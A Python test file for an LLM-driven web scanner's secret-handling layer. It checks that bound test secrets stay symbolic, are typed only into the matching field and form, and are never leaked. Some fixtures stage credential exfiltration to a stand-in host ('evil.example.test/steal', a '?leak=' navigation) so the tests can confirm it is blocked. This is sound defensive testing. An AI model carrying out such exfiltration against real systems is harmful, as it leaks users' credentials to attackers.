"""Agent 正常入力値提案ツール・文脈拘束入力・権限境界・checkpoint 再開テスト（fake Controller/session のみ）。"""
from __future__ import annotations

import asyncio
import json
from pathlib import Path
from types import SimpleNamespace

import pytest

from wscan.agent_harness import AgentHarness, AgentRunSpec
from wscan.agent_test_values import (
    AgentTestValueAdvisor,
    summarize_test_values_for_prompt,
)
from wscan.llm_agent_browser import (
    ALLOWED_AGENT_ACTIONS,
    AgentBrowserScanner,
    RUNTIME_PROFILE_CAPABILITIES,
    filter_probe_actions,
)
from wscan.permission_boundary import (
    BoundaryBudget,
    ExecutionProfile,
    PermissionBoundary,
)
from wscan.runtime_scope_guard import ScopePolicy
from wscan.test_values_runtime import ValueRuntime


class _FakeRegistry:
    def __init__(self):
        self.actions = {}


class _FakeController:
    def __init__(self):
        self.registry = SimpleNamespace(registry=_FakeRegistry())

    def action(self, description=""):
        def decorator(fn):
            self.registry.registry.actions[fn.__name__] = fn
            return fn
        return decorator


class _FakeNode:
    def __init__(self, *, name="", field_type="text", tag_name="input", elem_id=""):
        self.tag_name = tag_name
        self.attributes = {"name": name, "type": field_type}
        if elem_id:
            self.attributes["id"] = elem_id


class _FakeBrowserSession:
    def __init__(self, url, elements, form_contexts=None):
        self.url = url
        self.elements = dict(elements)
        self.form_contexts = dict(form_contexts or {})
        self.typed = []

    async def get_current_page_url(self):
        return self.url

    async def get_current_page(self):
        return SimpleNamespace(url=self.url)

    async def get_element_by_index(self, index):
        return self.elements.get(index)

    async def get_form_context_for_index(self, index):
        return self.form_contexts.get(index)

    async def type_bound_secret(self, *, node, text, clear, env_name):
        self.typed.append({
            "field": node.attributes.get("name"),
            "text": text,
            "clear": clear,
            "env_name": env_name,
        })


def _make_scope():
    return ScopePolicy(
        target_urls=("https://app.example.test",),
        access_urls=("https://app.example.test/login",),
        exclude_urls=("/admin",),
        login_url="https://app.example.test/login",
    )


def _make_runtime(monkeypatch, *, extra_rules=None, secret="SUPER_SECRET_TV_9911"):
    monkeypatch.setenv("WSCAN_TV_SAMPLE", secret)
    rules = [
        {
            "id": "env-rule",
            "name": "Env secret",
            "enabled": True,
            "purpose": "baseline",
            "match": {
                "field": {"mode": "exact", "value": "customer_code"},
                "url": {"mode": "exact", "value": "https://app.example.test/form"},
            },
            "value": {"generator": "env", "name": "WSCAN_TV_SAMPLE"},
            "overwrite": False,
        },
        {
            "id": "normal-rule",
            "name": "Normal city",
            "enabled": True,
            "purpose": "baseline",
            "match": {
                "field": {"mode": "exact", "value": "city"},
                "method": "POST",
                "carrier": "form",
                "operation": {"mode": "exact", "value": "POST /submit"},
            },
            "value": {"generator": "fixed", "value": "Osaka"},
            "overwrite": False,
        },
    ]
    if extra_rules:
        rules.extend(extra_rules)
    return ValueRuntime({"defaults": {"hint.email": "qa@example.test"}, "rules": rules})


def _make_advisor(runtime, *, runtime_profile="standard", execution_profile="agent", audit=None):
    scope = _make_scope()
    boundary = PermissionBoundary(
        execution_profile,
        scope_policy=scope,
        budget=BoundaryBudget(max_steps=10, max_requests=20),
        feature_enabled=True,
    )
    return AgentTestValueAdvisor(
        runtime=runtime,
        scope_policy=scope,
        target_urls=("https://app.example.test",),
        access_urls=("https://app.example.test/login",),
        exclude_urls=("/admin",),
        exclude_fields=("blocked_field",),
        permission_boundary=boundary,
        runtime_profile=runtime_profile,
        execution_profile=execution_profile,
        audit_hook=(audit.append if audit is not None else None),
    )


def test_agent_symbolic_suggestion_and_context_bound_trusted_input(monkeypatch):
    secret = "SUPER_SECRET_TV_9911"
    runtime = _make_runtime(monkeypatch, secret=secret)
    audit = []
    advisor = _make_advisor(runtime, audit=audit)

    # 1. Prompt summary contains only symbolic env name, never raw secret.
    summary = summarize_test_values_for_prompt(runtime)
    assert "WSCAN_TV_SAMPLE" in summary
    assert secret not in summary

    # 2. Suggest returns symbolic descriptor + opaque binding_id, never raw secret.
    sugg = advisor.suggest(
        field_name="customer_code",
        field_type="text",
        url="https://app.example.test/form",
        form_action="https://app.example.test/submit",
    )
    assert sugg["status"] == "suggested"
    assert sugg["trusted_input_available"] is True
    assert sugg["value"]["kind"] == "environment"
    assert sugg["value"]["name"] == "WSCAN_TV_SAMPLE"
    assert sugg["value"]["binding_id"].startswith("tvb_")
    assert secret not in json.dumps(sugg)
    assert secret not in json.dumps(audit)

    # 3. Trusted input succeeds when live URL origin+path, field, type, and form action match.
    session = _FakeBrowserSession(
        url="https://app.example.test/form",
        elements={3: _FakeNode(name="customer_code", field_type="text")},
        form_contexts={3: {"action": "/submit", "method": "POST"}},
    )
    typed = asyncio.run(advisor.input_bound(3, sugg["value"]["binding_id"], browser_session=session))
    assert typed == {"status": "typed", "kind": "environment", "name": "WSCAN_TV_SAMPLE", "field": "customer_code"}
    assert secret not in json.dumps(typed)
    assert secret not in json.dumps(audit)
    assert len(session.typed) == 1
    assert session.typed[0]["text"] == secret
    assert session.typed[0]["env_name"] == "WSCAN_TV_SAMPLE"


def test_agent_trusted_input_rejects_arbitrary_env_redirect_mismatch_and_protected(monkeypatch):
    secret = "SUPER_SECRET_TV_9911"
    runtime = _make_runtime(monkeypatch, secret=secret)
    advisor = _make_advisor(runtime)

    sugg = advisor.suggest(
        field_name="customer_code",
        field_type="text",
        url="https://app.example.test/form",
        form_action="https://app.example.test/submit",
    )
    bid = sugg["value"]["binding_id"]

    # Arbitrary model/page-provided env name is never accepted.
    s_ok = _FakeBrowserSession(
        "https://app.example.test/form",
        {1: _FakeNode(name="customer_code")},
        {1: {"action": "/submit", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, "WSCAN_TV_SAMPLE", browser_session=s_ok))["reason"] == "unknown_or_unbound_reference"
    assert asyncio.run(advisor.input_bound(1, "tvb_deadbeef", browser_session=s_ok))["reason"] == "unknown_or_unbound_reference"

    # Host-only redirect (same host, different path) is rejected.
    s_redir = _FakeBrowserSession(
        "https://app.example.test/other-path",
        {1: _FakeNode(name="customer_code")},
        {1: {"action": "/submit", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, bid, browser_session=s_redir))["reason"] == "url_context_mismatch"

    # Cross-origin form action exfiltration is rejected.
    s_xorigin = _FakeBrowserSession(
        "https://app.example.test/form",
        {1: _FakeNode(name="customer_code")},
        {1: {"action": "https://evil.example.test/steal", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, bid, browser_session=s_xorigin))["reason"] == "form_action_out_of_scope"

    # Form action path mismatch is rejected.
    s_act = _FakeBrowserSession(
        "https://app.example.test/form",
        {1: _FakeNode(name="customer_code")},
        {1: {"action": "/different", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, bid, browser_session=s_act))["reason"] == "form_action_mismatch"

    # Field name mismatch is rejected.
    s_fld = _FakeBrowserSession(
        "https://app.example.test/form",
        {1: _FakeNode(name="other_field")},
        {1: {"action": "/submit", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, bid, browser_session=s_fld))["reason"] == "field_mismatch"

    # Protected element (password/hidden/token) is rejected on both suggest and input_bound.
    assert advisor.suggest("password", "password", "https://app.example.test/form")["status"] == "protected"
    assert advisor.suggest("csrf_token", "text", "https://app.example.test/form")["status"] == "protected"
    assert advisor.suggest("note", "hidden", "https://app.example.test/form")["status"] == "protected"
    s_prot = _FakeBrowserSession(
        "https://app.example.test/form",
        {1: _FakeNode(name="customer_code", field_type="password")},
        {1: {"action": "/submit", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, bid, browser_session=s_prot))["reason"] == "protected_element"
    assert all(not s.typed for s in (s_ok, s_redir, s_xorigin, s_act, s_fld, s_prot))


def test_agent_scope_exclusion_and_optional_metadata_unknown_reasons(monkeypatch):
    monkeypatch.setenv("WSCAN_TV_OTHER", "OTHER_SECRET_7777")
    extra = [
        {
            "id": "env-post-only",
            "name": "POST-specific env",
            "enabled": True,
            "purpose": "baseline",
            "match": {
                "field": {"mode": "exact", "value": "customer_code"},
                "method": "POST",
            },
            "value": {"generator": "env", "name": "WSCAN_TV_OTHER"},
            "overwrite": False,
        },
    ]
    # Place method-specific env rule BEFORE generic env rule to test late metadata context mismatch.
    runtime = ValueRuntime({
        "rules": [
            extra[0],
            {
                "id": "env-generic",
                "name": "Generic env",
                "enabled": True,
                "purpose": "baseline",
                "match": {"field": {"mode": "exact", "value": "customer_code"}},
                "value": {"generator": "env", "name": "WSCAN_TV_SAMPLE"},
                "overwrite": False,
            },
            {
                "id": "method-rule",
                "name": "Method rule",
                "enabled": True,
                "purpose": "baseline",
                "match": {"field": {"mode": "exact", "value": "city"}, "method": "POST", "carrier": "form"},
                "value": {"generator": "fixed", "value": "Kyoto"},
                "overwrite": False,
            },
        ]
    }, environ={"WSCAN_TV_SAMPLE": "SAMPLE_SECRET_1111", "WSCAN_TV_OTHER": "OTHER_SECRET_7777"})
    advisor = _make_advisor(runtime)

    # Out-of-scope, excluded, and access-only URLs leak zero rule/env names.
    for bad_url in (
        "https://other.example.test/form",
        "https://app.example.test/admin/users",
        "https://app.example.test/login",
    ):
        denied = advisor.suggest("customer_code", "text", bad_url)
        assert denied["status"] == "denied"
        dumped = json.dumps(denied)
        assert "WSCAN_TV_" not in dumped and "env-generic" not in dumped

    assert advisor.suggest("blocked_field", "text", "https://app.example.test/form")["reason"] == "excluded_field"

    # Omitted method/carrier/operation returns unknown:<key> ignored reasons (R9).
    sugg_city = advisor.suggest("city", "text", "https://app.example.test/form")
    assert sugg_city["status"] == "suggested"
    assert sugg_city["value"] == "Tokyo"  # builtin fallback; advisory only
    assert any(ig["id"] == "method-rule" and ig["reason"].startswith("unknown:") for ig in sugg_city["ignored"])

    # Late-discovered POST form metadata resolves to a different rule/env -> reject without silent substitution!
    sugg_generic = advisor.suggest("customer_code", "text", "https://app.example.test/form")
    assert sugg_generic["rule_id"] == "env-generic"
    assert sugg_generic["value"]["name"] == "WSCAN_TV_SAMPLE"
    s_post = _FakeBrowserSession(
        "https://app.example.test/form",
        {2: _FakeNode(name="customer_code")},
        {2: {"action": "/submit", "method": "POST"}},
    )
    mismatch = asyncio.run(advisor.input_bound(2, sugg_generic["value"]["binding_id"], browser_session=s_post))
    assert mismatch["status"] == "denied"
    assert mismatch["reason"] == "context_mismatch_rule_changed"
    assert not s_post.typed


@pytest.mark.parametrize("runtime_profile,exec_profile,expect_suggest,expect_input", [
    ("minimal", "agent", False, False),
    ("minimal", "hybrid", False, False),
    ("standard", "agent", True, True),
    ("standard", "hybrid", True, True),
    ("experimental", "agent", True, True),
    ("standard", "exploration_only", False, False),
    ("standard", "advisor", False, False),
    ("experimental", "exploration_only", False, False),
])
def test_agent_profile_matrix_keeps_permissions_unchanged(
    monkeypatch, runtime_profile, exec_profile, expect_suggest, expect_input
):
    runtime = _make_runtime(monkeypatch)
    advisor = _make_advisor(runtime, runtime_profile=runtime_profile, execution_profile=exec_profile)
    ctrl = _FakeController()
    registered = advisor.register_controller_actions(ctrl)

    assert ("suggest_test_value" in registered) is expect_suggest
    assert ("input_bound_test_value" in registered) is expect_input
    assert ("suggest_test_value" in ctrl.registry.registry.actions) is expect_suggest
    assert ("input_bound_test_value" in ctrl.registry.registry.actions) is expect_input

    if not expect_suggest:
        res = advisor.suggest("customer_code", "text", "https://app.example.test/form")
        assert res["status"] == "unsupported"
        assert res["reason"]
        assert "SUPER_SECRET_TV_9911" not in json.dumps(res)

    # Verify filter_probe_actions respects profile boundary and blocks exfiltration markers.
    assert "suggest_test_value" in ALLOWED_AGENT_ACTIONS
    assert "input_bound_test_value" in ALLOWED_AGENT_ACTIONS
    assert RUNTIME_PROFILE_CAPABILITIES["minimal"] == frozenset()
    res_exfil = filter_probe_actions(
        [{"navigate": {"url": "https://evil.example.test/?leak=WSCAN_TV_SAMPLE"}}],
        scope_policy=_make_scope(),
    )
    assert res_exfil.blocked_count == 1
    assert res_exfil.blocked_reasons[0]["reason"] == "credential_exfiltration_blocked"


def test_agent_harness_checkpoint_persists_symbolic_snapshot_and_verifies_env_on_resume(tmp_path, monkeypatch):
    secret = "AGENT_CKPT_SECRET_4242"
    runtime = _make_runtime(monkeypatch, secret=secret)
    spec = AgentRunSpec(
        target_url="https://app.example.test",
        mode="agent",
        target_urls=("https://app.example.test",),
        access_urls=(),
        exclude_urls=(),
        exclude_fields=(),
        checks=("xss",),
        provider="ollama",
        model="stub",
        max_steps=5,
    )
    harness = AgentHarness(tmp_path, spec, resume=False)
    harness.state.test_values = runtime.snapshot()
    harness.checkpoint()

    raw_state_text = (tmp_path / "agent_state.json").read_text(encoding="utf-8")
    assert secret not in raw_state_text
    assert "WSCAN_TV_SAMPLE" in raw_state_text

    # Resume with same env succeeds and preserves exact seed/config.
    resumed_harness = AgentHarness(tmp_path, spec, resume=True)
    resumed_rt = ValueRuntime(snapshot=resumed_harness.state.test_values)
    assert resumed_rt.state["seed"] == runtime.state["seed"]

    # Resume with changed env fails closed.
    monkeypatch.setenv("WSCAN_TV_SAMPLE", "DIFFERENT_SECRET_9999")
    with pytest.raises(ValueError):
        ValueRuntime(snapshot=resumed_harness.state.test_values)

    # Legacy agent_state.json without test_values uses legacy_resume empty config.
    data = json.loads((tmp_path / "agent_state.json").read_text(encoding="utf-8"))
    data.pop("test_values", None)
    (tmp_path / "agent_state.json").write_text(json.dumps(data), encoding="utf-8")
    legacy_harness = AgentHarness(tmp_path, spec, resume=True)
    assert legacy_harness.state.test_values is None
    legacy_rt = ValueRuntime(snapshot=None, legacy_resume=True)
    assert legacy_rt.state["config"]["rules"] == []
    assert legacy_rt.state["config"]["defaults"] == {}


def test_minimal_new_agent_engine_and_scanner_preserve_masking_and_save_before_send(tmp_path, monkeypatch):
    """__new__ で生成した最小 AgentEngine/Scanner が AttributeError を起こさず、
    runtime 接続時は秘密登録と送信前保存失敗の fail-closed を維持することを検証する。
    """
    from wscan import output_masks
    from wscan.agent_engine import AgentEngine
    from wscan.test_values import ValueErrorConfig

    # 1. Minimal AgentEngine.__new__ without test_value_runtime attribute.
    minimal_agent = AgentEngine.__new__(AgentEngine)
    minimal_agent.url = "https://user:pass@app.example.test/home"
    minimal_agent.output_dir = tmp_path
    minimal_agent.target_urls = minimal_agent.access_urls = minimal_agent.exclude_urls = minimal_agent.allowed_llm_endpoints = []
    minimal_agent.proxy = minimal_agent.login_url = minimal_agent.llm_base_url = minimal_agent.ollama_url = ""
    minimal_agent.auth_user = minimal_agent.auth_pass = minimal_agent.totp_secret = ""
    minimal_agent.extra_headers = {}
    with minimal_agent._registered_secret_values():
        masked = output_masks.mask("visit https://user:pass@app.example.test/home")
    assert "user:pass" not in masked

    # 2. Attached test_value_runtime registers secrets continuously in _registered_secret_values
    #    and fails closed on save-before-send in both _run and _run_recon.
    secret = "MINIMAL_ENGINE_SECRET_8821"
    monkeypatch.setenv("WSCAN_TV_SAMPLE", secret)
    failing_rt = ValueRuntime(
        {"rules": [{
            "id": "env-save-check",
            "name": "Env check",
            "enabled": True,
            "purpose": "baseline",
            "match": {"field": {"mode": "exact", "value": "q"}},
            "value": {"generator": "env", "name": "WSCAN_TV_SAMPLE"},
            "overwrite": False,
        }]},
        persist=lambda: False,
    )
    minimal_agent.test_value_runtime = failing_rt
    minimal_agent.llm_provider = "ollama"
    minimal_agent.llm_model = "stub"
    minimal_agent.checks = ["xss"]
    minimal_agent.max_steps = 1
    minimal_agent.monitor = None
    with minimal_agent._registered_secret_values():
        assert secret not in output_masks.mask(f"token={secret}")

    with pytest.raises(ValueErrorConfig):
        asyncio.run(minimal_agent._run())
    with pytest.raises(ValueErrorConfig):
        asyncio.run(minimal_agent._run_recon())

    # 3. Minimal AgentBrowserScanner.__new__ without test_value_runtime attribute.
    minimal_scanner = AgentBrowserScanner.__new__(AgentBrowserScanner)
    minimal_scanner.target_url = "https://app.example.test/"
    minimal_scanner.checks = ["xss"]
    minimal_scanner.login_url = ""
    minimal_scanner.auth_user = ""
    minimal_scanner.auth_pass = ""
    minimal_scanner.totp_secret = ""
    minimal_scanner.runtime_profile = "standard"
    minimal_scanner.grounding_tools = False
    minimal_scanner._harness = None
    minimal_scanner._permission_boundary = PermissionBoundary("agent")
    assert minimal_scanner._registered_tool_names() == ()
    assert "https://app.example.test/" in minimal_scanner._build_task()
    assert "https://app.example.test/" in minimal_scanner._build_recon_task()
    ctrl = _FakeController()
    minimal_scanner._maybe_register_test_value_tools(ctrl)
    assert ctrl.registry.registry.actions == {}

